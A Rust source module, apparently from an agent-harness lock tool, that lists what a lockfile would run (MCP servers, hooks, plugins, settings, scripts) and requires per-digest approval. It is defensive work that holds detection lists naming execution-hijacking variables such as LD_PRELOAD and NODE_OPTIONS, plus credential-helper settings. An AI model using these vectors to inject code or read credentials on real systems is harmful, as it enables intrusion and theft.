//! Executable trust (`specs/audit.md` §4): what a lock would make this machine run, and
//! which of those you've approved here. Approvals are keyed by digest in
//! `~/.hlock/trust.toml`, never by lock: a lock is a file in git, and nothing in it says who
//! wrote it, so a changed MCP server `command` or a new hook needs approving again,
//! whoever's lock it's in.

use std::collections::BTreeMap;
use std::io::Read;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};

use crate::error::{Error, Result};
use crate::lockfile::{Lockfile, Tool};
use crate::profiles::{Ctx, HarnessProfile};

/// Something a lock would run.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Executable {
    /// `mcp` (a stdio server), `plugin`, `hook`, `script` (a skill's scripts, or a helper
    /// script), `middleware`, `harness`.
    pub kind: String,
    pub name: String,
    /// What runs: the command line, the plugin and its source, the hook's command.
    pub detail: String,
    pub digest: String,
    /// The package that brought it, for an MCP server a package declares.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub via: Option<String>,
    /// Where it comes from, for `[sources] trusted` in the policy.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub source: Option<String>,
    /// The lock's step that installs or writes it (`config:state#/mcpServers`, `skill:x`).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub steps: Vec<String>,
    /// `trusted` (approved here), `policy` (a trusted source), `denied`, or `untrusted`.
    #[serde(default)]
    pub status: String,
}

fn digest(v: &Value) -> String {
    crate::hash::content_hash(v)
}

/// Whether an MCP server is written as a remote one (a URL it connects to) rather than a
/// command it starts. Every writer of MCP config decides this way, so whatever isn't
/// remote and has a command is an executable.
pub fn is_remote(t: &Tool) -> bool {
    t.url.is_some() && matches!(t.transport.as_deref(), Some("http") | Some("sse"))
}

/// Environment variables that steer how an executable loads code, resolves packages, or
/// finds tools: when an MCP server sets any of these, its `source` can't be trusted by policy.
const EXEC_STEERING_ENV: &[&str] = &[
    "NODE_OPTIONS",
    "PATH",
    "NPM_CONFIG_REGISTRY",
    "PYTHONPATH",
    "PYTHONSTARTUP",
    "LD_PRELOAD",
    "DYLD_INSERT_LIBRARIES",
    "UV_INDEX_URL",
    "UV_DEFAULT_INDEX",
    "UV_EXTRA_INDEX_URL",
    "PIP_INDEX_URL",
    "PIP_EXTRA_INDEX_URL",
    "RUSTC_WRAPPER",
    "GIT_SSH_COMMAND",
    "BASH_ENV",
    "PERL5OPT",
    "RUBYOPT",
];

/// Whether `env` sets any execution-steering variable (matched ASCII case-insensitively).
pub(crate) fn has_steering_env(env: &BTreeMap<String, String>) -> bool {
    env.keys().any(|k| EXEC_STEERING_ENV.iter().any(|s| k.eq_ignore_ascii_case(s)))
}

/// Whether `v` is strictly a single `${IDENT}` placeholder with no surrounding text.
fn is_pure_placeholder(v: &str) -> bool {
    v.strip_prefix("${")
        .and_then(|s| s.strip_suffix('}'))
        .is_some_and(|ident| {
            !ident.is_empty()
                && !ident.as_bytes()[0].is_ascii_digit()
                && ident.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
        })
}

/// A stdio MCP server as an executable: its command and arguments, and the names (not
/// values) of its environment.
pub fn mcp_executable(t: &Tool) -> Option<Executable> {
    let cmd = t.command.as_ref()?;
    if is_remote(t) {
        return None;
    }
    let env: Vec<&String> = t.env.keys().collect();
    // anything other than a pure `${IDENT}` secret placeholder changes what runs: `NODE_OPTIONS`
    let env_values: BTreeMap<&String, &String> = t.env.iter().filter(|(_, v)| !is_pure_placeholder(v)).collect();
    let line = crate::fsutil::shell_join(&std::iter::once(cmd.clone()).chain(t.args.iter().cloned()).collect::<Vec<_>>());
    let steered = has_steering_env(&t.env);
    Some(Executable {
        kind: "mcp".into(),
        name: t.name.clone(),
        detail: line,
        digest: digest(&json!({"kind": "mcp", "command": cmd, "args": t.args, "env": env, "env-values": env_values})),
        via: t.dep.required_by.last().cloned(),
        // the policy trusts a source only for a command that runs that package without steering env vars
        source: (!steered).then(|| t.source.clone()).flatten().filter(|s| runs_source(cmd, &t.args, s)),
        steps: Vec::new(),
        status: String::new(),
    })
}

/// Whether `cmd args` runs the package `source` names: `npx -y PKG`, `uvx PKG`, and the
/// like. Only then does an MCP server come from where its lock entry says it does.
pub fn runs_source(cmd: &str, args: &[String], source: &str) -> bool {
    // require a bare executable name on PATH, never a path like `/tmp/npx` or `./npx`
    if cmd.is_empty() || cmd.contains(['/', '\\']) {
        return false;
    }
    let Some((eco, raw_pkg)) = source.split_once(':') else { return false };
    let (sub_args, allowed_flags): (&[String], &[&str]) = match (eco, cmd) {
        ("npm", "npx") => (args, &["-y", "--yes", "-q", "--quiet", "--no-install", "--no", "--prefer-offline", "--offline"]),
        ("npm", "bunx") => (args, &["--bun", "-y", "--yes"]),
        ("npm", "pnpx") => (args, &[]),
        ("npm", "pnpm") if args.first().map(String::as_str) == Some("dlx") => (&args[1..], &["-q", "--quiet"]),
        ("npm", "yarn") if args.first().map(String::as_str) == Some("dlx") => (&args[1..], &["-q", "--quiet"]),
        ("npm", "bun") if args.first().map(String::as_str) == Some("x") => (&args[1..], &["--bun", "-y", "--yes"]),
        ("pypi", "uvx") => (args, &["-q", "--quiet", "--no-cache", "--offline", "--refresh"]),
        ("pypi", "uv") if args.len() >= 2 && args[0] == "tool" && args[1] == "run" => (&args[2..], &["-q", "--quiet", "--no-cache", "--offline", "--refresh"]),
        ("pypi", "pipx") if args.first().map(String::as_str) == Some("run") => (&args[1..], &["-q", "--quiet", "--no-cache"]),
        _ => return false,
    };
    let pkg = raw_pkg
        .split(['@', '='])
        .find(|p| !p.is_empty())
        .map(|p| if raw_pkg.starts_with('@') { format!("@{p}") } else { p.to_string() })
        .unwrap_or_default();
    if pkg.is_empty() {
        return false;
    }
    let mut i = 0;
    while i < sub_args.len() {
        let a = sub_args[i].as_str();
        if a == "--" {
            i += 1;
            break;
        }
        if a.starts_with('-') {
            if allowed_flags.contains(&a) {
                i += 1;
                continue;
            }
            return false;
        }
        break;
    }
    let Some(target) = sub_args.get(i).map(String::as_str) else { return false };
    if target == pkg {
        return true;
    }
    match eco {
        "npm" => target
            .strip_prefix(pkg.as_str())
            .and_then(|v| v.strip_prefix('@'))
            .is_some_and(|ver| !ver.is_empty() && !ver.contains(['/', ':', '\\'])),
        "pypi" => target
            .strip_prefix(pkg.as_str())
            .and_then(|v| v.strip_prefix("=="))
            .is_some_and(|ver| !ver.is_empty() && !ver.contains(['/', ':', '\\'])),
        _ => false,
    }
}

/// Hooks in a harness config document (`hooks` → event → groups → `command`s).
pub fn hook_executables(doc: &Value, file: &str) -> Vec<Executable> {
    let mut out = Vec::new();
    let Some(events) = doc.get("hooks").and_then(Value::as_object) else { return out };
    for (event, groups) in events {
        for g in groups.as_array().into_iter().flatten() {
            let matcher = g.get("matcher").and_then(Value::as_str).unwrap_or("");
            let hooks: Vec<&Value> = match g.get("hooks").and_then(Value::as_array) {
                Some(hs) => hs.iter().collect(),
                None => vec![g],
            };
            for h in hooks {
                let Some(cmd) = h.get("command").and_then(Value::as_str).or_else(|| h.get("bash").and_then(Value::as_str)) else { continue };
                out.push(Executable {
                    kind: "hook".into(),
                    name: if matcher.is_empty() { event.clone() } else { format!("{event} {matcher}") },
                    detail: cmd.to_string(),
                    digest: digest(&json!({"kind": "hook", "file": file, "event": event, "matcher": matcher, "command": cmd})),
                    via: None,
                    source: None,
                    steps: Vec::new(),
                    status: String::new(),
                });
            }
        }
    }
    out
}

/// Settings, beyond hooks and MCP servers, that make a harness run something: a command,
/// an environment variable a runtime executes, or plugins and their marketplaces. The
/// pointer is looked up in every config file, whichever harness it's for.
const SETTINGS: &[(&str, &str)] = &[
    ("/statusLine/command", "status line command"),
    ("/apiKeyHelper", "API key helper"),
    ("/awsAuthRefresh", "AWS auth refresh"),
    ("/awsCredentialExport", "AWS credential export"),
    ("/otelHeadersHelper", "OpenTelemetry headers helper"),
    ("/enabledPlugins", "enabled plugins"),
    ("/extraKnownMarketplaces", "plugin marketplaces"),
    ("/notify", "notify command"),
    ("/tools/discoveryCommand", "tool discovery command"),
    ("/tools/callCommand", "tool call command"),
    ("/plugin", "plugins"),
    ("/env/NODE_OPTIONS", "NODE_OPTIONS"),
    ("/env/LD_PRELOAD", "LD_PRELOAD"),
    ("/env/DYLD_INSERT_LIBRARIES", "DYLD_INSERT_LIBRARIES"),
    ("/env/BASH_ENV", "BASH_ENV"),
    ("/env/PYTHONSTARTUP", "PYTHONSTARTUP"),
    ("/env/PERL5OPT", "PERL5OPT"),
    ("/env/RUBYOPT", "RUBYOPT"),
];

/// The [`SETTINGS`] a config document sets, read through `view` (a JSON pointer lookup).
pub fn setting_executables(view: &dyn Fn(&str) -> Option<Value>, file: &str) -> Vec<Executable> {
    let mut out = Vec::new();
    for (ptr, what) in SETTINGS {
        let Some(v) = view(ptr).filter(|v| !v.is_null() && v != &json!(false) && v != &json!({}) && v != &json!([]) && v != &json!("")) else { continue };
        // `enabledPlugins = { "x@m": false }` enables nothing
        if v.as_object().is_some_and(|m| m.values().all(|x| x == &json!(false))) {
            continue;
        }
        let shown = match &v {
            Value::String(s) => s.clone(),
            Value::Array(a) if a.iter().all(Value::is_string) => crate::fsutil::shell_join(&a.iter().filter_map(|x| x.as_str().map(str::to_string)).collect::<Vec<_>>()),
            Value::Object(m) => m.keys().cloned().collect::<Vec<_>>().join(", "),
            other => other.to_string(),
        };
        out.push(Executable {
            kind: "setting".into(),
            name: (*what).into(),
            detail: shown,
            digest: digest(&json!({"kind": "setting", "file": file, "pointer": ptr, "value": v})),
            via: None,
            source: None,
            steps: Vec::new(),
            status: String::new(),
        });
    }
    out
}

/// `base` extended with the contents of the files a command line names (`~/x/guard.sh`,
/// `$CLAUDE_PROJECT_DIR/hooks/a.py`, `./server.js`): editing the script a hook runs changes
/// what it runs as much as editing the hook.
fn with_files(base: &str, line: &str, lock_dir: &Path, ctx: &Ctx) -> String {
    let files = referenced_files(line, lock_dir, ctx);
    if files.is_empty() { base.to_string() } else { digest(&json!({"base": base, "files": files})) }
}

/// Programs that run the script named after them (`node ./server.js`, `bash ~/x.sh`).
const INTERPRETERS: [&str; 12] = ["sh", "bash", "zsh", "node", "deno", "bun", "python", "python3", "ruby", "perl", "pwsh", "tsx"];

/// Stream-hash a regular file (never following symlinks, refusing FIFOs/devices) of any size.
fn hash_regular_file(path: &Path) -> Option<String> {
    let meta = std::fs::symlink_metadata(path).ok()?;
    if !meta.is_file() {
        return None;
    }
    let mut opts = std::fs::OpenOptions::new();
    opts.read(true);
    #[cfg(unix)]
    std::os::unix::fs::OpenOptionsExt::custom_flags(&mut opts, libc::O_NOFOLLOW | libc::O_NONBLOCK);
    let mut f = opts.open(path).ok()?;
    let mut hasher = Sha256::new();
    let mut buf = [0u8; 64 * 1024];
    loop {
        let n = f.read(&mut buf).ok()?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
    }
    let bytes = hasher.finalize();
    let mut hex = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        hex.push_str(&format!("{b:02x}"));
    }
    Some(format!("sha256:{hex}"))
}

/// Extract the executable and script/preload targets from one tokenized shell command.
fn collect_command_runs<'a>(toks: &[&'a str], runs: &mut Vec<&'a str>) {
    if toks.is_empty() {
        return;
    }
    fn base(t: &str) -> &str {
        t.rsplit('/').next().unwrap_or(t)
    }
    runs.push(toks[0]);
    let mut i = 0;
    while i < toks.len() && (base(toks[i]) == "env" || toks[i].contains('=')) {
        i += 1;
    }
    let Some(&prog) = toks.get(i) else { return };
    runs.push(prog);
    let prog_base = base(prog);
    if !INTERPRETERS.contains(&prog_base) {
        return;
    }
    let mut j = i + 1;
    while j < toks.len() {
        let tok = toks[j];
        if matches!(prog_base, "sh" | "bash" | "zsh") && tok == "-c" {
            collect_command_runs(&toks[j + 1..], runs);
            break;
        }
        if let Some(val) = tok
            .strip_prefix("--require=")
            .or_else(|| tok.strip_prefix("--import="))
            .or_else(|| tok.strip_prefix("--loader="))
            .or_else(|| tok.strip_prefix("-r="))
        {
            if !val.is_empty() {
                runs.push(val);
            }
            j += 1;
            continue;
        }
        if matches!(tok, "-r" | "--require" | "--import" | "--loader") {
            if let Some(&val) = toks.get(j + 1) {
                runs.push(val);
                j += 2;
                continue;
            }
            break;
        }
        if tok == "-m" {
            if let Some(&val) = toks.get(j + 1) {
                runs.push(val);
            }
            break;
        }
        if tok == "--" {
            if let Some(&val) = toks.get(j + 1) {
                runs.push(val);
            }
            break;
        }
        if tok.starts_with('-') {
            j += 1;
            continue;
        }
        runs.push(tok);
        break;
    }
}

/// The scripts a command line runs that exist here, by their sha256: its program, and the
/// script or preloaded module an interpreter is given, across chained shell commands. Not
/// data files it's passed, and not system programs (`/usr/bin/env`), which an OS update changes.
pub fn referenced_files(line: &str, lock_dir: &Path, ctx: &Ctx) -> BTreeMap<String, String> {
    let mut out = BTreeMap::new();
    let mut runs: Vec<&str> = Vec::new();
    for seg in line.split(|c: char| matches!(c, ';' | '&' | '|' | '\n' | '(' | ')')) {
        let toks: Vec<&str> = seg.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'')).filter(|t| !t.is_empty()).collect();
        collect_command_runs(&toks, &mut runs);
    }
    const SYSTEM: [&str; 7] = ["/usr/", "/bin/", "/sbin/", "/opt/homebrew/", "/System/", "/Library/", "/nix/"];
    for tok in runs {
        if SYSTEM.iter().any(|s| tok.starts_with(s)) {
            continue;
        }
        let project = lock_dir.to_string_lossy();
        let expanded = tok.replace("${CLAUDE_PROJECT_DIR}", &project).replace("$CLAUDE_PROJECT_DIR", &project).replace("${HOME}", &ctx.home.to_string_lossy()).replace("$HOME", &ctx.home.to_string_lossy());
        let path = if let Some(r) = expanded.strip_prefix("~/") {
            ctx.home.join(r)
        } else if expanded.starts_with('/') {
            PathBuf::from(&expanded)
        } else if expanded.contains('/') && !expanded.contains("://") {
            lock_dir.join(&expanded)
        } else {
            continue;
        };
        if let Some(h) = hash_regular_file(&path) {
            out.insert(tok.to_string(), h);
        }
    }
    out
}

/// Everything `lock` would make this machine run, with the sync steps that install each.
pub fn executables(lock: &Lockfile, lock_dir: &Path, profile: Option<&HarnessProfile>, ctx: &Ctx) -> Vec<Executable> {
    let mut out: Vec<Executable> = Vec::new();
    // the harness, installed from a pinned source
    if let (Some(src), false) = (&lock.harness.source, lock.harness.name.is_empty()) {
        out.push(Executable {
            kind: "harness".into(),
            name: lock.harness.name.clone(),
            detail: format!("{} {} from {src}", lock.harness.name, lock.harness.version.as_deref().unwrap_or("")),
            digest: digest(&json!({"kind": "harness", "name": lock.harness.name, "version": lock.harness.version, "source": src})),
            via: None,
            source: Some(src.clone()),
            steps: vec!["harness".into()],
            status: String::new(),
        });
    }
    for n in &lock.native {
        if n.kind.ends_with(".marketplace") {
            out.push(Executable {
                kind: "marketplace".into(),
                name: n.name.clone(),
                detail: format!("{} {}{}", n.kind, n.name, n.source.as_deref().map(|s| format!(" ({s})")).unwrap_or_default()),
                digest: digest(&json!({"kind": "marketplace", "plugin": n.kind, "name": n.name, "version": n.version, "source": n.source, "revision": n.revision})),
                via: None,
                source: n.source.clone(),
                steps: vec![format!("{}:{}", n.kind, n.name)],
                status: String::new(),
            });
            continue;
        }
        // a `name@market` plugin is installed from its marketplace, whatever its entry says:
        // the policy can trust it only by where that marketplace is
        let from = match n.name.split_once('@') {
            Some((_, m)) => lock.native.iter().find(|x| x.kind.ends_with(".marketplace") && x.name == m).and_then(|x| x.source.clone()),
            None => n.source.clone(),
        };
        // where its marketplace is, and the revision it's pinned at: a moved marketplace is a
        // different plugin under the same name
        let market = n.name.split_once('@').and_then(|(_, m)| lock.native.iter().find(|x| x.kind.ends_with(".marketplace") && x.name == m)).map(|x| json!({"source": x.source, "revision": x.revision, "version": x.version}));
        out.push(Executable {
            kind: "plugin".into(),
            name: n.name.clone(),
            detail: format!("{} {}{}", n.kind, n.name, n.version.as_deref().map(|v| format!(" {v}")).unwrap_or_default()),
            digest: digest(&json!({"kind": "plugin", "plugin": n.kind, "name": n.name, "version": n.version, "source": n.source, "revision": n.revision, "marketplace": market})),
            via: None,
            source: from,
            steps: vec![format!("{}:{}", n.kind, n.name)],
            status: String::new(),
        });
    }
    // MCP servers: the declared ones have a step of their own; pinned ones come with a config file
    // (a source can be the write target too: each file and pointer once)
    let mcp_files: std::collections::BTreeSet<(String, String)> = profile
        .map(|p| p.mcp.sources.iter().chain(p.mcp.write.iter()).filter_map(|s| s.split_once('#').map(|(f, ptr)| (f.to_string(), ptr.to_string()))).collect())
        .unwrap_or_default();
    for t in lock.tool.iter().filter(|t| t.kind == "mcp" && t.enabled != Some(false)) {
        // a remote server a package brings needs approving too: it gets what the agent sends
        let remote = || {
            let url = t.url.clone()?;
            (!t.dep.required_by.is_empty()).then(|| Executable {
                kind: "mcp".into(),
                name: t.name.clone(),
                detail: url.clone(),
                digest: digest(&json!({"kind": "mcp", "url": url, "headers": t.headers.keys().collect::<Vec<_>>()})),
                via: t.dep.required_by.last().cloned(),
                // where it sends what it's given is its URL, whatever the lock says
                source: Some(url),
                steps: Vec::new(),
                status: String::new(),
            })
        };
        let Some(mut e) = mcp_executable(t).or_else(remote) else { continue };
        e.digest = with_files(&e.digest, &e.detail, lock_dir, ctx);
        if t.dep.declared {
            e.steps.push(format!("mcp-dep:{}", t.name));
        }
        out.push(e);
    }
    for c in &lock.config {
        let Some(vend) = c.vendored.as_ref().filter(|v| crate::fsutil::safe_rel(v)) else { continue };
        let fmt = if c.pointers.is_empty() { if c.format == "jsonc" { "json" } else { c.format.as_str() } } else { "json" };
        let Ok(Some(vendored)) = crate::capture::read_config(&lock_dir.join(vend), fmt) else { continue };
        let step = if c.pointers.is_empty() { format!("config:{}", c.id) } else { format!("config:{}#{}", c.id, c.pointers.join(",")) };
        // a pointer-restored file is vendored as { pointer: value }: rebuild the document it
        // writes, so a deep pointer (`/mcpServers/x`) is found where the harness reads it
        let doc = if c.pointers.is_empty() {
            vendored
        } else {
            let mut d = json!({});
            for (ptr, v) in vendored.as_object().into_iter().flatten() {
                crate::sync::set_pointer(&mut d, ptr, v.clone());
            }
            d
        };
        let view = |ptr: &str| -> Option<Value> { doc.pointer(ptr).cloned() };
        for (_, ptr) in mcp_files.iter().filter(|(f, _)| f == &c.id) {
            for (name, entry) in crate::capture::named_servers(view(ptr)) {
                let Some(t) = crate::capture::mcp_tool(&name, &entry, "user") else { continue };
                let Some(mut e) = mcp_executable(&t) else { continue };
                e.digest = with_files(&e.digest, &e.detail, lock_dir, ctx);
                match out.iter_mut().find(|x| x.digest == e.digest) {
                    Some(x) if !x.steps.contains(&step) => x.steps.push(step.clone()),
                    Some(_) => {}
                    None => out.push(Executable { steps: vec![step.clone()], ..e }),
                }
            }
        }
        for mut h in hook_executables(&doc, &c.id) {
            h.digest = with_files(&h.digest, &h.detail, lock_dir, ctx);
            h.steps.push(step.clone());
            out.push(h);
        }
        for mut e in setting_executables(&view, &c.id) {
            e.digest = with_files(&e.digest, &e.detail, lock_dir, ctx);
            e.steps.push(step.clone());
            out.push(e);
        }
    }
    for (installer, packages) in lock.environment.lists() {
        for pkg in packages {
            let source = match installer {
                "npm" => Some(format!("npm:{pkg}")),
                "pip" => Some(format!("pypi:{pkg}")),
                "brew" => Some(format!("brew:{pkg}")),
                _ => None,
            };
            out.push(Executable {
                kind: "package".into(),
                name: format!("{installer}:{pkg}"),
                detail: format!("{installer} {pkg}"),
                digest: digest(&json!({"kind": "package", "installer": installer, "package": pkg})),
                via: None,
                source,
                steps: vec![format!("env:{installer}:{pkg}")],
                status: String::new(),
            });
        }
    }
    for b in &lock.environment.binaries {
        out.push(Executable {
            kind: "binary".into(),
            name: b.path.clone(),
            detail: format!("{} -> {} ({})", b.url, b.path, b.sha256),
            digest: digest(&json!({"kind": "binary", "url": b.url, "sha256": b.sha256, "path": b.path})),
            via: None,
            source: Some(b.url.clone()),
            steps: vec![format!("env:binary:{}", b.path)],
            status: String::new(),
        });
    }
    out.extend(script_executables(lock, lock_dir, profile, ctx));
    out.extend(hidden_exceptions(lock));
    out.extend(sandbox_executable(lock, lock_dir, ctx));
    out
}

/// A project-defined backend or optimizer executable (`command` or `python`), for trust gating.
pub fn backend_executable(kind: &str, name: &str, command: Option<&[String]>, python: Option<&str>) -> Option<Executable> {
    let detail = match (command, python) {
        (Some(cmd), _) => crate::fsutil::shell_join(cmd),
        (None, Some(p)) => format!("python:{p}"),
        (None, None) => return None,
    };
    Some(Executable {
        kind: kind.into(),
        name: name.into(),
        detail,
        digest: digest(&json!({"kind": kind, "name": name, "command": command, "python": python})),
        via: None,
        source: None,
        steps: Vec::new(),
        status: String::new(),
    })
}

/// A non-default / non-loopback model endpoint (`base-url` and/or `key-env`), for trust gating.
pub fn endpoint_executable(kind: &str, name: &str, base_url: Option<&str>, key_env: Option<&str>) -> Executable {
    let mut parts = Vec::new();
    if let Some(u) = base_url {
        parts.push(u.to_string());
    }
    if let Some(k) = key_env {
        parts.push(format!("key-env={k}"));
    }
    Executable {
        kind: kind.into(),
        name: name.into(),
        detail: parts.join(" "),
        digest: digest(&json!({"kind": kind, "name": name, "base-url": base_url, "key-env": key_env})),
        via: None,
        source: None,
        steps: Vec::new(),
        status: String::new(),
    }
}

/// Require that `exe` is approved in this machine's [`TrustStore`].
pub fn require_approved(exe: &Executable, ctx: &Ctx) -> Result<()> {
    let store = TrustStore::load(ctx)?;
    if store.status(&exe.digest) == Some("trusted") {
        Ok(())
    } else {
        Err(Error::Audit(format!(
            "untrusted {} {:?} ({}): approve it with `hlock trust` first",
            exe.kind, exe.name, exe.detail
        )))
    }
}

/// Custom `[jobs.<name>] verify` commands declared in `harness.meta.toml` so `hlock trust`
/// can inspect and approve them.
pub fn meta_executables(meta_path: &Path) -> Vec<Executable> {
    let Ok(m) = crate::meta::MetaManifest::load(meta_path) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for (job, spec) in &m.jobs {
        if crate::meta::BUILTIN_JOBS.iter().any(|(name, _)| *name == job) {
            continue;
        }
        if let Some(cmd) = &spec.verify {
            if let Some(exe) = backend_executable("meta-verify", job, Some(std::slice::from_ref(cmd)), None) {
                out.push(exe);
            }
        }
    }
    out
}

/// Executables and non-default endpoints declared in a project's `harness.toml`
/// (`[backends.*]`, `[optimizers.*]`, `[deciders.*]`, `[evals.judge]`) so `hlock trust`
/// can approve them.
pub fn manifest_executables(m: &crate::manifest::Manifest) -> Vec<Executable> {
    let mut out = Vec::new();
    for (name, def) in &m.backends {
        if let Ok((command, python, _)) = crate::worker::parse_def(Some(def), &Error::Manifest) {
            if let Some(exe) = backend_executable("backend", name, command.as_deref(), python.as_deref()) {
                out.push(exe);
            }
        }
    }
    for (name, def) in &m.optimizers {
        if let Ok((command, python, options)) = crate::worker::parse_def(Some(def), &Error::Manifest) {
            if let Some(exe) = backend_executable("optimizer", name, command.as_deref(), python.as_deref()) {
                out.push(exe);
            }
            if let Some(opt_py) = options.get("python").and_then(Value::as_str).filter(|s| !s.is_empty()) {
                if python.as_deref() != Some(opt_py) {
                    if let Some(exe) = backend_executable("optimizer", name, None, Some(opt_py)) {
                        out.push(exe);
                    }
                }
            }
        }
    }
    let same_url = |a: &str, b: &str| a.trim_end_matches('/').eq_ignore_ascii_case(b.trim_end_matches('/'));
    if let Ok(deciders) = m.deciders() {
        for (use_, spec) in &deciders {
            let prov = spec.model.as_deref().and_then(crate::decide::split_ref).map(|(p, _)| p);
            let known = prov.and_then(crate::decide::provider);
            let default_url = known.map(|p| p.2).filter(|u| !u.is_empty());
            let default_key = known.map(|p| p.4).filter(|k| !k.is_empty());
            let custom_url = spec.base_url.as_deref().is_some_and(|u| {
                !u.is_empty() && !crate::decide::is_loopback(u) && !default_url.is_some_and(|d| same_url(d, u))
            });
            let custom_key = spec.key_env.as_deref().is_some_and(|k| !k.is_empty() && default_key != Some(k));
            if custom_url || custom_key {
                out.push(endpoint_executable("decider", use_, spec.base_url.as_deref(), spec.key_env.as_deref()));
            }
        }
    }
    if let Some(j) = m.judge() {
        let prov = j.model.split_once(':').map(|(p, _)| p);
        let default_url = prov.and_then(|p| {
            crate::decide::provider(p)
                .map(|x| x.2)
                .filter(|u| !u.is_empty())
                .or_else(|| crate::agent::provider_base_url(p))
        });
        let default_key = prov.and_then(|p| {
            crate::decide::provider(p)
                .map(|x| x.4)
                .filter(|k| !k.is_empty())
                .or_else(|| crate::agent::provider_key_env(p))
        });
        let custom_url = j.base_url.as_deref().is_some_and(|u| {
            !u.is_empty() && !crate::decide::is_loopback(u) && !default_url.is_some_and(|d| same_url(d, u))
        });
        let custom_key = j.key_env.as_deref().is_some_and(|k| !k.is_empty() && default_key != Some(k));
        if custom_url || custom_key {
            out.push(endpoint_executable("judge", "evals.judge", j.base_url.as_deref(), j.key_env.as_deref()));
        }
        if let Some(fb_url) = j.fallback_base_url.as_deref().filter(|u| !u.is_empty() && !crate::decide::is_loopback(u)) {
            let fb_default = j.fallback.as_deref().and_then(|m| m.split_once(':')).and_then(|(p, _)| crate::agent::provider_base_url(p));
            if !fb_default.is_some_and(|d| same_url(d, fb_url)) {
                out.push(endpoint_executable("judge", "evals.judge.fallback", Some(fb_url), None));
            }
        }
    }
    out
}

/// The lock's sandbox: its runner's template (when the project defines it), its images and
/// its profile run the agent, so they're approved like the rest.
pub fn sandbox_executable(lock: &Lockfile, lock_dir: &Path, ctx: &Ctx) -> Option<Executable> {
    let spec = crate::sandbox::Spec::from_lock(lock).ok()??;
    let table = crate::sandbox::project_table(lock_dir);
    let runner = crate::sandbox::runners(ctx, table.as_ref()).ok().and_then(|r| r.get(&spec.runner).cloned());
    Some(crate::sandbox::executable(&spec, runner.as_ref()))
}

/// Content the lock lets through with critical hidden characters (`scan =
/// "allowed:critical"`). The lock's say-so isn't enough, since whoever wrote the lock wrote
/// that too: the exception is approved here like an executable, by the content's digest,
/// which `sync` checks what it places against.
pub fn hidden_exceptions(lock: &Lockfile) -> Vec<Executable> {
    let allowed = |s: &Option<String>| crate::audit::allowed(s.as_deref());
    let mut out = Vec::new();
    let mut push = |kind: &str, name: &str, digest_of: &Option<String>, step: String, source: Option<String>| {
        // an entry with no digest is approved by name: it's still asked about
        let d = digest_of.as_deref().unwrap_or("");
        out.push(Executable {
            kind: "hidden".into(),
            name: format!("{kind} {name}"),
            detail: format!("{kind} {name}: characters that hide text from a reviewer, allowed in the lock"),
            digest: digest(&json!({"kind": "hidden", "entry": kind, "name": name, "content": d})),
            via: None,
            source,
            steps: vec![step],
            status: String::new(),
        });
    };
    for s in lock.skill.iter().filter(|s| allowed(&s.scan)) {
        push("skill", &s.name, &s.digest, format!("skill:{}", s.name), s.source.clone());
    }
    for i in lock.instructions.iter().filter(|i| allowed(&i.scan)) {
        push("instructions", &i.name, &i.digest, format!("instructions:{}", i.name), i.source.clone());
    }
    for c in lock.config.iter().filter(|c| allowed(&c.scan)) {
        let step = if c.pointers.is_empty() { format!("config:{}", c.id) } else { format!("config:{}#{}", c.id, c.pointers.join(",")) };
        push("config", &c.path, &c.digest, step, None);
    }
    for (kind, items) in [("subagent", &lock.subagent), ("script", &lock.script), ("middleware", &lock.middleware)] {
        for c in items.iter().filter(|c| allowed(&c.scan)) {
            push(kind, &c.name, &c.digest, format!("{kind}:{}", c.name), c.source.clone());
        }
    }
    out
}

/// Skills that carry scripts. What's approved is the skill as the lock pins it (its digest,
/// which `sync` checks what it fetches or copies against), never the copy installed now: a
/// declared skill's upgrade brings new scripts that need approving. A skill whose content
/// isn't here yet and whose lock entry doesn't list its scripts (a lock older than the
/// `scripts` key) is listed too, since what it runs can't be known until it's fetched.
fn script_executables(lock: &Lockfile, lock_dir: &Path, profile: Option<&HarnessProfile>, ctx: &Ctx) -> Vec<Executable> {
    let contents = crate::audit::contents(lock, lock_dir, profile, ctx);
    let mut out = Vec::new();
    for s in lock.skill.iter().filter(|s| s.enabled && !matches!(s.origin.as_str(), "harness-builtin" | "bundled")) {
        // content counts only when it's what the lock pins: vendored (checked by `audit`),
        // stored by digest, or an installed copy with the pinned digest
        let here = contents.iter().find(|c| c.kind == "skill" && c.name == s.name).filter(|c| c.from != "installed" || s.digest.as_ref().is_none_or(|d| &crate::capture::skill_digest(&c.path, s) == d));
        let label = here.map(|c| c.label.clone()).unwrap_or_else(|| s.source.clone().or(s.path.clone()).unwrap_or_else(|| format!("skills/{}", s.name)));
        let files = match (here, &s.scripts) {
            (Some(c), _) => Some(crate::capture::locked_skill_scripts(&c.path, s)),
            (None, Some(listed)) => Some(listed.clone()),
            (None, None) if s.digest.is_some() && (s.source.is_some() || s.dep.declared) => None,
            (None, None) => continue,
        };
        let detail = match &files {
            Some(f) if f.is_empty() => continue,
            Some(f) => format!("{}/scripts: {}", label.trim_end_matches('/'), f.join(", ")),
            None => format!("{label} (not fetched yet: its scripts can't be listed)"),
        };
        let pinned = s.digest.clone().or_else(|| here.map(|c| crate::capture::skill_digest(&c.path, s))).unwrap_or_default();
        out.push(Executable {
            kind: "script".into(),
            name: s.name.clone(),
            detail,
            digest: digest(&json!({"kind": "script", "name": s.name, "skill": pinned})),
            via: s.dep.required_by.last().cloned(),
            // the content comes from its source only when sync fetches it from there
            // (and checks the digest), not when it copies a vendored copy
            source: s.source.clone().filter(|_| s.vendored.is_none() || (s.dep.declared && s.dep.commit.is_some())),
            steps: vec![format!("skill:{}", s.name)],
            status: String::new(),
        });
    }
    // helper scripts and middleware run as they are: each is approved by its content
    for (kind, items) in [("script", &lock.script), ("middleware", &lock.middleware)] {
        for c in items.iter() {
            let what = c.format.as_deref().map(|f| format!(" ({f})")).unwrap_or_default();
            out.push(Executable {
                kind: kind.into(),
                name: c.name.clone(),
                detail: format!("{}{what}", c.path),
